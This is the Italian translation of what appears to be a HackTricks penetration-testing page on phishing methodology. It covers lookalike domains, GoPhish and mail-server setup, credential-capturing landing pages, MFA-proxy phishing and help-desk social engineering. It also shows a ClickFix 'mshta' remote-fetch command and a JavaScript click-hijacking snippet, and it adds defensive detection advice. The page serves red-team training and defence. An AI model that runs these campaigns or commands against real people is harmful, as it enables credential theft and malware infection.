# <span class="translation-source-anchor" id="phishing-methodology"></span>Metodologia del phishing

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="methodology"></span>Metodologia

1. Ricognizione della vittima
   1. Seleziona il **dominio della vittima**.
   2. Esegui una semplice enumerazione web **cercando i portali di accesso** utilizzati dalla vittima e **decidi** quale **imitare**.
   3. Usa alcune tecniche di **OSINT** per **trovare indirizzi e-mail**.
2. Prepara l'ambiente
   1. **Acquista il dominio** che utilizzerai per la valutazione di phishing
   2. **Configura i record correlati al servizio e-mail** (SPF, DMARC, DKIM, rDNS)
   3. Configura il VPS con **gophish**
3. Prepara la campagna
   1. Prepara il **modello di e-mail**
   2. Prepara la **pagina web** per sottrarre le credenziali
4. Avvia la campagna!

## <span class="translation-source-anchor" id="generate-similar-domain-names-or-buy-a-trusted-domain"></span>Genera nomi di dominio simili oppure acquista un dominio affidabile

### <span class="translation-source-anchor" id="domain-name-variation-techniques"></span>Tecniche di variazione del nome di dominio

- **Parola chiave**: il nome di dominio **contiene** una **parola chiave** importante del dominio originale (ad es., zelster.com-management.com).<sup>[[1]](#references)</sup>
- **Sottodominio con trattino**: sostituisci il **punto con un trattino** in un sottodominio (ad es., www-zelster.com).
- **Nuovo TLD**: stesso dominio con un **nuovo TLD** (ad es., zelster.org)
- **Omoglifo**: **sostituisce** una lettera nel nome di dominio con **lettere dall'aspetto simile** (ad es., zelfser.com).


{{#ref}}
homograph-attacks.md
{{#endref}}
- **Trasposizione:** **scambia due lettere** nel nome di dominio (ad es., zelsetr.com).
- **Singolarizzazione/pluralizzazione**: aggiunge o rimuove una «s» alla fine del nome di dominio (ad es., zeltsers.com).
- **Omissione**: **rimuove una** delle lettere dal nome di dominio (ad es., zelser.com).
- **Ripetizione:** **ripete una** delle lettere nel nome di dominio (ad es., zeltsser.com).
- **Sostituzione**: come un omoglifo, ma meno furtiva. Sostituisce una delle lettere nel nome di dominio, magari con una lettera vicina a quella originale sulla tastiera (ad es., zektser.com).
- **Suddivisione in sottodomini**: inserisce un **punto** all'interno del nome di dominio (ad es., ze.lster.com).
- **Inserimento**: **inserisce una lettera** nel nome di dominio (ad es., zerltser.com).
- **Punto mancante**: aggiunge il TLD al nome di dominio (ad es., zelstercom.com).

**Strumenti automatici**

- [**dnstwist**](https://github.com/elceef/dnstwist)
- [**urlcrazy**](https://github.com/urbanadventurer/urlcrazy)

**Siti web**

- [https://dnstwist.it/](https://dnstwist.it)
- [https://dnstwister.report/](https://dnstwister.report)
- [https://www.internetmarketingninjas.com/tools/free-tools/domain-typo-generator/](https://www.internetmarketingninjas.com/tools/free-tools/domain-typo-generator/)

### <span class="translation-source-anchor" id="bitflipping"></span>Bit flipping

Esiste la **possibilità che alcuni bit memorizzati o in transito vengano invertiti automaticamente** a causa di vari fattori, come brillamenti solari, raggi cosmici o errori hardware.

Quando questo concetto viene **applicato alle richieste DNS**, è possibile che il **dominio ricevuto dal server DNS** non corrisponda a quello richiesto inizialmente.

Ad esempio, la modifica di un singolo bit nel dominio "windows.com" può trasformarlo in "windnws.com".

Gli aggressori possono **approfittarne registrando più domini ottenuti tramite bit flipping** , simili al dominio della vittima. Il loro obiettivo è reindirizzare gli utenti legittimi verso la propria infrastruttura.

Per ulteriori informazioni, leggi [https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/](https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/).<sup>[[10]](#references)[[11]](#references)</sup>

### <span class="translation-source-anchor" id="buy-a-trusted-domain"></span>Acquistare un dominio affidabile

Puoi cercare in [https://www.expireddomains.net/](https://www.expireddomains.net) un dominio scaduto che potresti utilizzare.\
Per assicurarti che il dominio scaduto che intendi acquistare **abbia già una buona SEO** , puoi verificare come è classificato su:

- [http://www.fortiguard.com/webfilter](http://www.fortiguard.com/webfilter)
- [https://urlfiltering.paloaltonetworks.com/query/](https://urlfiltering.paloaltonetworks.com/query/)

## <span class="translation-source-anchor" id="discovering-emails"></span>Individuare indirizzi e-mail

- [https://github.com/laramies/theHarvester](https://github.com/laramies/theHarvester) (100% gratuito)
- [https://phonebook.cz/](https://phonebook.cz) (100% gratuito)
- [https://maildb.io/](https://maildb.io)
- [https://hunter.io/](https://hunter.io)
- [https://anymailfinder.com/](https://anymailfinder.com)

Per **individuare altri** indirizzi e-mail validi o **verificare quelli** che hai già individuato, puoi controllare se riesci a forzarli tramite brute force sui server SMTP della vittima. [Scopri qui come verificare o individuare gli indirizzi e-mail](../../network-services-pentesting/pentesting-smtp/index.html#username-bruteforce-enumeration).\
Inoltre, non dimenticare che se gli utenti utilizzano **un portale web per accedere alla propria posta elettronica**, puoi verificare se è vulnerabile agli attacchi di **brute force sui nomi utente** e, se possibile, sfruttare la vulnerabilità.

## <span class="translation-source-anchor" id="configuring-gophish"></span>Configurare GoPhish

### <span class="translation-source-anchor" id="installation"></span>Installazione

Puoi scaricarlo da [https://github.com/gophish/gophish/releases/tag/v0.11.0](https://github.com/gophish/gophish/releases/tag/v0.11.0)

Scaricalo e decomprimilo in `/opt/gophish`, quindi esegui `/opt/gophish/gophish`\
Nell'output ti verrà fornita una password per l'utente amministratore sulla porta 3333. Accedi quindi a quella porta e usa le credenziali per modificare la password dell'amministratore. Potrebbe essere necessario inoltrare quella porta in locale:

```bash
ssh -L 3333:127.0.0.1:3333 <user>@<ip>
```

### <span class="translation-source-anchor" id="configuration"></span>Configurazione

**Configurazione del certificato TLS**

Prima di questo passaggio, dovresti aver **già acquistato il dominio** che intendi usare, che deve **puntare** all'**indirizzo IP del VPS** su cui stai configurando **gophish**.

```bash
DOMAIN="<domain>"
wget https://dl.eff.org/certbot-auto
chmod +x certbot-auto
sudo apt install snapd
sudo snap install core
sudo snap refresh core
sudo apt-get remove certbot
sudo snap install --classic certbot
sudo ln -s /snap/bin/certbot /usr/bin/certbot
certbot certonly --standalone -d "$DOMAIN"
mkdir /opt/gophish/ssl_keys
cp "/etc/letsencrypt/live/$DOMAIN/privkey.pem" /opt/gophish/ssl_keys/key.pem
cp "/etc/letsencrypt/live/$DOMAIN/fullchain.pem" /opt/gophish/ssl_keys/key.crt​
```

**Configurazione della posta**

Inizia l'installazione: `apt-get install postfix`

Aggiungi quindi il dominio ai seguenti file:

- `/etc/postfix/virtual_domains`
- `/etc/postfix/transport`
- `/etc/postfix/virtual_regexp`

Modifica anche queste variabili in `/etc/postfix/main.cf`:

`myhostname = <domain>`\
`mydestination = $myhostname, <domain>, localhost.com, localhost`

Infine, modifica i file **`/etc/hostname`** e **`/etc/mailname`** impostandoli sul tuo nome di dominio, quindi **riavvia il VPS.**

Crea ora un **record DNS A** di `mail.<domain>` che punti all'**indirizzo IP** del VPS e un **record DNS MX** che punti a `mail.<domain>`

Ora proviamo a inviare un'email:

```bash
apt install mailutils
echo "This is the body of the email" | mail -s "This is the subject line" test@email.com
```

**Configurazione di Gophish**

Interrompi l'esecuzione di Gophish e configuriamolo.\
Modifica `/opt/gophish/config.json` come segue (nota l'uso di https):

```bash
{
        "admin_server": {
                "listen_url": "127.0.0.1:3333",
                "use_tls": true,
                "cert_path": "gophish_admin.crt",
                "key_path": "gophish_admin.key"
        },
        "phish_server": {
                "listen_url": "0.0.0.0:443",
                "use_tls": true,
                "cert_path": "/opt/gophish/ssl_keys/key.crt",
                "key_path": "/opt/gophish/ssl_keys/key.pem"
        },
        "db_name": "sqlite3",
        "db_path": "gophish.db",
        "migrations_prefix": "db/db_",
        "contact_address": "",
        "logging": {
                "filename": "",
                "level": ""
        }
}
```

**Configurazione del servizio Gophish**

Per creare il servizio Gophish, in modo da poterlo avviare automaticamente e gestirlo come servizio, puoi creare il file `/etc/init.d/gophish` con il seguente contenuto:

```bash
#!/bin/bash
# /etc/init.d/gophish
# initialization file for stop/start of gophish application server
#
# chkconfig: - 64 36
# description: stops/starts gophish application server
# processname:gophish
# config:/opt/gophish/config.json
# From https://github.com/gophish/gophish/issues/586

# define script variables

processName=Gophish
process=gophish
appDirectory=/opt/gophish
logfile=/var/log/gophish/gophish.log
errfile=/var/log/gophish/gophish.error

start() {
    echo 'Starting '${processName}'...'
    cd ${appDirectory}
    nohup ./$process >>$logfile 2>>$errfile &
    sleep 1
}

stop() {
    echo 'Stopping '${processName}'...'
    pid=$(/bin/pidof ${process})
    kill ${pid}
    sleep 1
}

status() {
    pid=$(/bin/pidof ${process})
    if [["$pid" != ""| "$pid" != "" ]]; then
        echo ${processName}' is running...'
    else
        echo ${processName}' is not running...'
    fi
}

case $1 in
    start|stop|status) "$1" ;;
esac
```

Completa la configurazione del servizio e verifica che funzioni eseguendo:

```bash
mkdir /var/log/gophish
chmod +x /etc/init.d/gophish
update-rc.d gophish defaults
#Check the service
service gophish start
service gophish status
ss -l | grep "3333\|443"
service gophish stop
```

## <span class="translation-source-anchor" id="configuring-mail-server-and-domain"></span>Configurazione del server di posta e del dominio

### <span class="translation-source-anchor" id="wait--be-legit"></span>Attendi e sii legittimo

Più un dominio è vecchio, meno è probabile che venga rilevato come spam. Dovresti quindi aspettare il più a lungo possibile (almeno 1 settimana) prima della valutazione di phishing. Inoltre, se inserisci una pagina relativa a un settore con una buona reputazione, la reputazione ottenuta sarà migliore.

Nota che, anche se devi aspettare una settimana, puoi completare subito la configurazione.

### <span class="translation-source-anchor" id="configure-reverse-dns-rdns-record"></span>Configurazione del record DNS inverso (rDNS)

Imposta un record rDNS (PTR) che risolva l'indirizzo IP del VPS nel nome di dominio.

### <span class="translation-source-anchor" id="sender-policy-framework-spf-record"></span>Record Sender Policy Framework (SPF)

Devi **configurare un record SPF per il nuovo dominio**. Se non sai cos’è un record SPF, [**leggi questa pagina**](../../network-services-pentesting/pentesting-smtp/index.html#spf).

Puoi usare [https://www.spfwizard.net/](https://www.spfwizard.net) per generare la tua policy SPF (usa l’IP del server VPS).

![Modulo della procedura guidata SPF per generare un record SPF per un dominio di phishing](<../../images/image (1037).png>)

Questo è il contenuto da inserire in un record TXT nel dominio:

```bash
v=spf1 mx a ip4:ip.ip.ip.ip ?all
```

### <span class="translation-source-anchor" id="domain-based-message-authentication-reporting--conformance-dmarc-record"></span>Record DMARC (Domain-based Message Authentication, Reporting & Conformance)

Devi **configurare un record DMARC per il nuovo dominio**. Se non sai cos’è un record DMARC, [**leggi questa pagina**](../../network-services-pentesting/pentesting-smtp/index.html#dmarc).

Devi creare un nuovo record DNS TXT per il nome host `_dmarc.<domain>` con il seguente contenuto:

```bash
v=DMARC1; p=none
```

### <span class="translation-source-anchor" id="domainkeys-identified-mail-dkim"></span>Posta identificata tramite chiavi di dominio (DKIM)

Devi **configurare un DKIM per il nuovo dominio**. Se non sai cos’è un record DKIM, [**leggi questa pagina**](../../network-services-pentesting/pentesting-smtp/index.html#dkim).

Questo tutorial si basa su: [https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy](https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy).<sup>[[5]](#references)</sup>

> [!TIP]
> Devi concatenare entrambi i valori B64 generati dalla chiave DKIM:
>
> ```
> v=DKIM1; h=sha256; k=rsa; p=MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA0wPibdqPtzYk81njjQCrChIcHzxOp8a1wjbsoNtka2X9QXCZs+iXkvw++QsWDtdYu3q0Ofnr0Yd/TmG/Y2bBGoEgeE+YTUG2aEgw8Xx42NLJq2D1pB2lRQPW4IxefROnXu5HfKSm7dyzML1gZ1U0pR5X4IZCH0wOPhIq326QjxJZm79E1nTh3xj" "Y9N/Dt3+fVnIbMupzXE216TdFuifKM6Tl6O/axNsbswMS1TH812euno8xRpsdXJzFlB9q3VbMkVWig4P538mHolGzudEBg563vv66U8D7uuzGYxYT4WS8NVm3QBMg0QKPWZaKp+bADLkOSB9J2nUpk4Aj9KB5swIDAQAB
> ```

### <span class="translation-source-anchor" id="test-your-email-configuration-score"></span>Verifica il punteggio della configurazione email

Puoi farlo usando [https://www.mail-tester.com/](https://www.mail-tester.com)\
Ti basta visitare la pagina e inviare un’email all’indirizzo indicato:

```bash
echo "This is the body of the email" | mail -s "This is the subject line" test-iimosa79z@srv1.mail-tester.com
```

Puoi anche **verificare la configurazione email** inviando un’email a `check-auth@verifier.port25.com` e **leggendo la risposta** (per farlo dovrai **aprire** la porta **25** e consultare la risposta nel file _/var/mail/root_ se invii l’email come root).\
Verifica di aver superato tutti i test:

```bash
==========================================================
Summary of Results
==========================================================
SPF check:          pass
DomainKeys check:   neutral
DKIM check:         pass
Sender-ID check:    pass
SpamAssassin check: ham
```

Puoi anche inviare un **messaggio a un account Gmail sotto il tuo controllo** e controllare le **intestazioni dell’email** nella posta in arrivo di Gmail: nell’intestazione `Authentication-Results` dovrebbe essere presente `dkim=pass`.

```
Authentication-Results: mx.google.com;
       spf=pass (google.com: domain of contact@example.com designates --- as permitted sender) smtp.mail=contact@example.com;
       dkim=pass header.i=@example.com;
```

### <span class="translation-source-anchor" id="removing-from-spamhouse-blacklist"></span>​Rimozione dalla blacklist di Spamhouse

La pagina [www.mail-tester.com](https://www.mail-tester.com) può indicarti se il tuo dominio è bloccato da Spamhouse. Puoi richiedere la rimozione del tuo dominio/IP all’indirizzo: ​[https://www.spamhaus.org/lookup/](https://www.spamhaus.org/lookup/)

### <span class="translation-source-anchor" id="removing-from-microsoft-blacklist"></span>Rimozione dalla blacklist di Microsoft

​​Puoi richiedere la rimozione del tuo dominio/IP all’indirizzo [https://sender.office.com/](https://sender.office.com).

## <span class="translation-source-anchor" id="create--launch-gophish-campaign"></span>Crea e avvia una campagna GoPhish

### <span class="translation-source-anchor" id="sending-profile"></span>Profilo di invio

- Imposta un **nome identificativo** per il profilo del mittente
- Decidi da quale account inviare le email di phishing. Suggerimenti: _noreply, support, servicedesk, salesforce..._
- Puoi lasciare vuoti nome utente e password, ma assicurati di selezionare «Ignore Certificate Errors»

![Crea e avvia una campagna GoPhish - Profilo di invio: puoi lasciare vuoti nome utente e password, ma assicurati di selezionare Ignore Certificate Errors](<../../images/image (253) (1) (2) (1) (1) (2) (2) (3) (3) (5) (3) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (10) (15) (2).png>)

> [!TIP]
> Si consiglia di usare la funzione «**Send Test Email**» per verificare che tutto funzioni.\
> Ti consiglio di **inviare le email di prova a indirizzi 10min mail** per evitare di finire in una blacklist durante i test.

### <span class="translation-source-anchor" id="email-template"></span>Modello email

- Imposta un **nome identificativo** per il modello
- Poi scrivi un **oggetto** (niente di strano, solo qualcosa che ti aspetteresti di leggere in una normale email)
- Assicurati di aver selezionato «**Add Tracking Image**»
- Scrivi il **modello dell'email** (puoi usare variabili come nell'esempio seguente):

```html
<html>
<head>
    <title></title>
</head>
<body>
<p class="MsoNormal"><span style="font-size:10.0pt;font-family:&quot;Verdana&quot;,sans-serif;color:black">Dear {{.FirstName}} {{.LastName}},</span></p>
<br />
Note: We require all user to login an a very suspicios page before the end of the week, thanks!<br />
<br />
Regards,</span></p>

WRITE HERE SOME SIGNATURE OF SOMEONE FROM THE COMPANY

<p>{{.Tracker}}</p>
</body>
</html>
```

Per **aumentare la credibilità dell'email**, si consiglia di usare una firma presa da un'email del cliente. Ecco alcuni suggerimenti:

- Invia un'email a un **indirizzo inesistente** e controlla se la risposta contiene una firma.
- Cerca **indirizzi email pubblici** , come info@ex.com, press@ex.com o public@ex.com, invia loro un'email e attendi una risposta.
- Prova a contattare un **indirizzo email valido individuato** e attendi una risposta

![Profilo di invio - Modello email: prova a contattare un indirizzo email valido individuato e attendi una risposta](<../../images/image (80).png>)

> [!TIP]
> Il modello email consente anche di **allegare file da inviare**. Se desideri anche sottrarre challenge NTLM usando file o documenti appositamente creati, [leggi questa pagina](../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md).

### <span class="translation-source-anchor" id="landing-page"></span>Pagina di destinazione

- Scrivi un **nome**
- **Scrivi il codice HTML** della pagina web. Puoi anche **importare** pagine web.
- Seleziona **Capture Submitted Data** e **Capture Passwords**
- Imposta un **reindirizzamento**

![Modello email - Pagina di destinazione: seleziona Capture Submitted Data e Capture Passwords](<../../images/image (826).png>)

> [!TIP]
> Di solito dovrai modificare il codice HTML della pagina ed eseguire alcuni test in locale (magari usando un server Apache) **finché non sarai soddisfatto del risultato.** Poi inserisci quel codice HTML nell'apposito riquadro.\
> Nota: se hai bisogno di **usare risorse statiche** per l'HTML (ad esempio file CSS e JS), puoi salvarle in _**/opt/gophish/static/endpoint**_ e poi accedervi da _**/static/\<filename>**_

> [!TIP]
> Per il reindirizzamento, potresti **reindirizzare gli utenti alla pagina web principale legittima** della vittima oppure, ad esempio, reindirizzarli a _/static/migration.html_ , inserire una **rotellina di caricamento (**[**https://loading.io/**](https://loading.io)**) per 5 secondi e poi indicare che il processo è riuscito**.

### <span class="translation-source-anchor" id="users--groups"></span>Utenti e gruppi

- Imposta un nome
- **Importa i dati** (tieni presente che, per usare il modello dell'esempio, ti servono nome, cognome e indirizzo email di ogni utente)

![Pagina di destinazione - Utenti e gruppi: Importa i dati (tieni presente che, per usare il modello dell'esempio, ti servono nome, cognome e indirizzo email di ogni utente)](<../../images/image (163).png>)

### <span class="translation-source-anchor" id="campaign"></span>Campagna

Infine, crea una campagna scegliendo un nome, il modello email, la pagina di destinazione, l'URL, il profilo di invio e il gruppo. Tieni presente che l'URL sarà il link inviato alle vittime

Tieni presente che il **profilo di invio consente di inviare un'email di prova per vedere come apparirà l'email di phishing finale**:

![Utenti e gruppi - Campagna: Tieni presente che il profilo di invio consente di inviare un'email di prova per vedere come apparirà l'email di phishing finale](<../../images/image (192).png>)

Quando è tutto pronto, avvia semplicemente la campagna!

## <span class="translation-source-anchor" id="website-cloning"></span>Clonazione di siti web

Se per qualsiasi motivo vuoi clonare il sito web, consulta la seguente pagina:


{{#ref}}
clone-a-website.md
{{#endref}}

## <span class="translation-source-anchor" id="c2-gated-certificate-repair-lure-on-a-compromised-site"></span>Esca per la riparazione di certificati, controllata tramite C2, su un sito compromesso

JavaScript iniettato in un sito legittimo può limitare un’esca watering hole ai visitatori Windows e all’host previsto, quindi interrogare un endpoint dell’operatore prima di sostituire la pagina. In un flusso osservato, `GET /image-check?t=<datetime>` il server selezionava i visitatori in base all’indirizzo IP e alla geolocalizzazione: **HTTP 200 manteneva la pagina reale**, mentre l’assenza di risposta faceva sì che un falso avviso di certificato di Chrome, localizzato, la sostituisse. Si tratta di una sostituzione della pagina lato client, non di un errore TLS del browser; il ramo con C2 non disponibile è l’esca, quindi un controllo fallito non lascia intatta la pagina.<sup>[[16]](#references)</sup>

Il pulsante **Installa certificato** dell’avviso inviava `POST /report-url` con JSON contenente `window.location.href` e avviava il download di un MSI. L’utente doveva comunque eseguire il programma di installazione. Dopo l’esecuzione, la backdoor inviava `/register-ip`; alle visite successive a quell’host, il server poteva quindi restituire la risposta con la pagina normale. Le tre richieste distinguono la selezione dei visitatori, un clic e l’esecuzione; il solo download non dimostra che il programma di installazione sia stato eseguito.<sup>[[16]](#references)</sup>

## <span class="translation-source-anchor" id="backdoored-documents--files"></span>Documenti e file con backdoor

In alcune valutazioni di phishing (principalmente per i Red Team) potresti voler anche **inviare file contenenti una backdoor di qualche tipo** (magari un C2 o semplicemente qualcosa che attivi un'autenticazione).\
Consulta la seguente pagina per alcuni esempi:


{{#ref}}
phishing-documents.md
{{#endref}}

## <span class="translation-source-anchor" id="phishing-mfa"></span>Phishing dell’autenticazione a più fattori

### <span class="translation-source-anchor" id="via-proxy-mitm"></span>Tramite proxy MitM

L'attacco precedente è piuttosto ingegnoso, perché simuli un sito web reale e raccogli le informazioni inserite dall'utente. Purtroppo, se l'utente non inserisce la password corretta o se l'applicazione simulata è configurata con l'autenticazione a due fattori, **queste informazioni non ti consentiranno di impersonare l'utente ingannato**.

È qui che strumenti come [**evilginx2**](https://github.com/kgretzky/evilginx2), [**CredSniper**](https://github.com/ustayready/CredSniper) e [**muraena**](https://github.com/muraenateam/muraena) sono utili. Questo strumento ti consente di realizzare un attacco simile a un MitM. In sostanza, l'attacco funziona nel modo seguente:

1. **Simuli il modulo di accesso** della pagina web reale.
2. L'utente **invia** le proprie **credenziali** alla tua pagina falsa e lo strumento le invia alla pagina web reale, **verificando che le credenziali siano valide**.
3. Se l'account è configurato con **l'autenticazione a due fattori (2FA)**, la pagina MitM la richiederà e, quando l'**utente la inserisce** , lo strumento la invierà alla pagina web reale.
4. Una volta autenticato l'utente, tu, in qualità di aggressore, avrai **acquisito le credenziali, il codice 2FA, il cookie e tutte le informazioni** di ogni interazione durante l'attacco MitM eseguito dallo strumento.

### <span class="translation-source-anchor" id="via-vnc"></span>Tramite VNC

E se invece di **inviare la vittima a una pagina malevola** con lo stesso aspetto di quella originale, la inviassi a una **sessione VNC con un browser collegato alla vera pagina web**? Potrai vedere cosa fa, rubare la password, l’MFA utilizzata, i cookie...\
Puoi farlo con [**EvilnVNC**](https://github.com/JoelGMSec/EvilnoVNC).<sup>[[3]](#references)[[4]](#references)</sup>

## <span class="translation-source-anchor" id="detecting-the-detection"></span>Rilevare il rilevamento

Ovviamente, uno dei modi migliori per sapere se sei stato scoperto è **cercare il tuo dominio nelle blacklist**. Se compare nell’elenco, significa che in qualche modo il tuo dominio è stato rilevato come sospetto.\
Un modo semplice per verificare se il tuo dominio compare in una blacklist è usare [https://malwareworld.com/](https://malwareworld.com)

Tuttavia, ci sono altri modi per sapere se la vittima **sta cercando attivamente attività di phishing sospette in rete** , come spiegato in:


{{#ref}}
detecting-phising.md
{{#endref}}

Puoi **acquistare un dominio con un nome molto simile** a quello della vittima **e/o generare un certificato** per un **sottodominio** di un dominio che controlli tu, **contenente** la **parola chiave** del dominio della vittima. Se la **vittima** effettua qualsiasi tipo di **interazione DNS o HTTP** con questi domini, saprai che **sta cercando attivamente** domini sospetti e dovrai agire con molta discrezione.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="evaluate-the-phishing"></span>Valutare il phishing

Usa [**Phishious** ](https://github.com/Rices/Phishious)per valutare se la tua email finirà nella cartella della posta indesiderata, verrà bloccata o avrà successo.

## <span class="translation-source-anchor" id="high-touch-identity-compromise-help-desk-mfa-reset"></span>Compromissione dell’identità tramite intervento diretto (reimpostazione dell’MFA da parte dell’help desk)

I gruppi di intrusione moderni saltano sempre più spesso del tutto le esche via email e **prendono di mira direttamente il flusso di lavoro dell’assistenza tecnica/recupero dell’identità** per aggirare l’MFA.  L’attacco è interamente basato sul principio «living off the land»: una volta ottenute credenziali valide, gli operatori si spostano lateralmente usando gli strumenti di amministrazione integrati; non serve alcun malware.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="attack-flow"></span>Flusso dell’attacco
1. Ricognizione della vittima 
   * Raccogliere informazioni personali e aziendali da LinkedIn, fughe di dati, GitHub pubblico e così via.  
   * Individuare le identità di alto valore (dirigenti, personale IT e finanziario) e ricostruire l’**esatta procedura dell’help desk** per reimpostare password/MFA.
2. Ingegneria sociale in tempo reale  
   * Contattare l’help desk per telefono, su Teams o in chat, spacciandosi per la persona presa di mira (spesso con **numero chiamante falsificato** o **voce clonata**).  
   * Fornire i dati personali identificativi (PII) raccolti in precedenza per superare la verifica basata sulle conoscenze.  
   * Convincere l’operatore a **reimpostare il segreto MFA** o a eseguire uno **scambio di SIM** sul numero di cellulare registrato.
3. Azioni immediate dopo l’accesso (entro 60 minuti nei casi reali)  
   * Ottenere un punto d’appoggio tramite un qualsiasi portale SSO web.  
   * Enumerare AD/AzureAD usando gli strumenti integrati (senza rilasciare binari):
     ```powershell
     # list directory groups & privileged roles
     Get-ADGroup -Filter * -Properties Members | ?{$_.Members -match $env:USERNAME}

     # AzureAD / Graph – list directory roles
     Get-MgDirectoryRole | ft DisplayName,Id

     # Enumerate devices the account can login to
     Get-MgUserRegisteredDevice -UserId <user@corp.local>
     ```
   * Movimento laterale tramite **WMI**, **PsExec** o agenti **RMM** legittimi già inseriti nella whitelist dell’ambiente.

### <span class="translation-source-anchor" id="detection--mitigation"></span>Rilevamento e mitigazione
* Considerate il recupero dell’identità tramite help desk come un’**operazione privilegiata** : richiedete un’autenticazione rafforzata e l’approvazione di un responsabile.
* Implementate regole di **Identity Threat Detection & Response (ITDR)** / **UEBA** che generino avvisi in caso di:  
  * modifica del metodo MFA + autenticazione da un nuovo dispositivo o da una nuova area geografica.  
  * elevazione immediata dello stesso principal (da utente ad amministratore).  
* Registrate le chiamate all’help desk e imponete una **richiamata a un numero già registrato** prima di qualsiasi reimpostazione.
* Implementate **Just-In-Time (JIT) / Privileged Access** affinché gli account appena reimpostati **non** ereditino automaticamente token con privilegi elevati.

---

## <span class="translation-source-anchor" id="at-scale-deception--seo-poisoning--clickfix-campaigns"></span>Inganni su larga scala – avvelenamento SEO e campagne “ClickFix”
I gruppi criminali comuni compensano i costi delle operazioni mirate con attacchi di massa che trasformano **motori di ricerca e reti pubblicitarie nel canale di distribuzione**.<sup>[[6]](#references)</sup>

1. L’**avvelenamento SEO / malvertising** spinge in cima agli annunci dei motori di ricerca un risultato falso, ad esempio `chromium-update[.]site`.
2. La vittima scarica un piccolo **loader di prima fase** (spesso JS/HTA/ISO). Esempi osservati da Unit 42:
   * `RedLine stealer`
   * `Lumma stealer`
   * `Lampion Trojan`
3. Il loader esfiltra cookie del browser e database delle credenziali, quindi scarica un **loader silenzioso** che decide – *in tempo reale* – se distribuire:
   * RAT (ad es. AsyncRAT, RustDesk)
   * ransomware / wiper
   * componente di persistenza (chiave Run del registro + attività pianificata)

### <span class="translation-source-anchor" id="hardening-tips"></span>Suggerimenti per il rafforzamento della sicurezza
* Bloccate i domini registrati di recente e applicate **Advanced DNS / URL Filtering** anche alle *inserzioni pubblicitarie nei risultati di ricerca* , oltre che alle e-mail.
* Limitate l’installazione del software a pacchetti MSI firmati o provenienti dallo Store e vietate l’esecuzione di `HTA`, `ISO` e `VBS` tramite criteri.
* Monitorate i processi figlio dei browser che avviano programmi di installazione:
  ```yaml
  - parent_image: /Program Files/Google/Chrome/*
    and child_image: *\\*.exe
  ```
* Cercate LOLBin frequentemente sfruttati dai loader di prima fase (ad es. `regsvr32`, `curl`, `mshta`).

### <span class="translation-source-anchor" id="download-button-click-hijacking-with-tds-handoff"></span>Dirottamento dei clic sul pulsante di download con passaggio tramite TDS
Alcuni portali software falsi mantengono l’`href` visibile del download puntato all’URL **reale** di GitHub/release, ma dirottano la **prima** interazione dell’utente tramite JavaScript e lo indirizzano invece a una catena di **Traffic Distribution System (TDS)** .<sup>[[9]](#references)</sup>

```javascript
const cachedOpen = window.open;
document.addEventListener(isChromeDesktop() ? "mousedown" : "click", (e) => {
  if (!isEligibleClick(e.target)) return;
  cachedOpen(generateRuntimeURL({referrer: location.href, userDestination: extractClickedLink(e.target)}));
  e.stopImmediatePropagation();
  e.preventDefault();
}, true);
```

Caratteristiche principali:
- L’hook viene eseguito di solito nella **fase di cattura** (`true`) su `document`, quindi si attiva prima dei gestori del sito.
- Chrome spesso usa `mousedown` invece di `click` per mantenere il reindirizzamento associato a un **gesto dell’utente** valido e migliorare l’elusione del blocco dei popup.
- Alcune varianti aprono in anticipo `about:blank` o simulano clic con `<a target="_blank">` e assegnano solo in seguito l’URL TDS.
- I limiti lato browser si trovano spesso in `localStorage`, quindi il **primo clic** può raggiungere il malware, mentre gli aggiornamenti o i nuovi tentativi rimandano al link visibile dall’aspetto innocuo.
- Il TDS può applicare filtri in base a referrer, dominio di ingresso, area geografica, impronta digitale di browser/dispositivo, controlli VPN/datacenter, contesto del clic e contatori per sessione, rendendo non deterministici i replay degli analisti.

Idee per i difensori:
- Confrontare l’**href** `href` con la destinazione di navigazione **effettiva** generata al momento del clic.
- Cercare gestori `document.addEventListener(..., true)` che chiamano sia `preventDefault()` sia `stopImmediatePropagation()` insieme a `window.open`, `about:blank` o clic simulati su ancore.
- Considerare i gruppi di domini di download di software registrati di recente che caricano tutti la stessa fase CloudFront/JS come un modello di avvelenamento SEO/TDS ad alto valore indicativo.

### <span class="translation-source-anchor" id="clickfix-from-fake-verification-pages--archive-looking-lolbas-fetches"></span>ClickFix da pagine di verifica false + recuperi di LOLBAS che sembrano archivi
Alcuni rami TDS terminano su una pagina di verifica falsa (in stile Cloudflare/IUAM) che dice alla vittima di eseguire un binario Windows attendibile, ad esempio:<sup>[[9]](#references)</sup>

```cmd
C:\Windows\SysWOW64\mshta.exe https://example[.]com/navy.7z
```

Notes:
- `mshta.exe` esegue l’**HTA/VBScript all’inizio della risposta**, anche se l’URL finge di puntare a un archivio `.7z`; i dati dell’archivio aggiunti in coda possono essere una semplice esca.
- Le fasi successive continuano spesso a mentire sul tipo di file (`.rtf` per PowerShell, `.asar` per Python, ZIP con binari imbottiti) e poi passano al **mappaggio manuale dei PE / all’esecuzione in memoria**.
- Se state rispondendo a una di queste catene, preservate **rete e memoria dalla prima esecuzione riuscita**: i replay successivi potrebbero mostrare solo un percorso innocuo con installer/SFX oppure fallire perché il rilascio del payload/della chiave era legato alla sessione TDS originale.

### <span class="translation-source-anchor" id="clickfix-dll-delivery-tradecraft-fake-cert-update"></span>Tecniche di distribuzione di DLL ClickFix (falso aggiornamento CERT)
* Esca: avviso CERT nazionale clonato con un pulsante **Aggiorna** che mostra istruzioni di “correzione” passo passo. Alle vittime viene detto di eseguire un batch che scarica una DLL e la esegue tramite `rundll32`.<sup>[[12]](#references)</sup>
* Catena batch tipica osservata:
  ```cmd
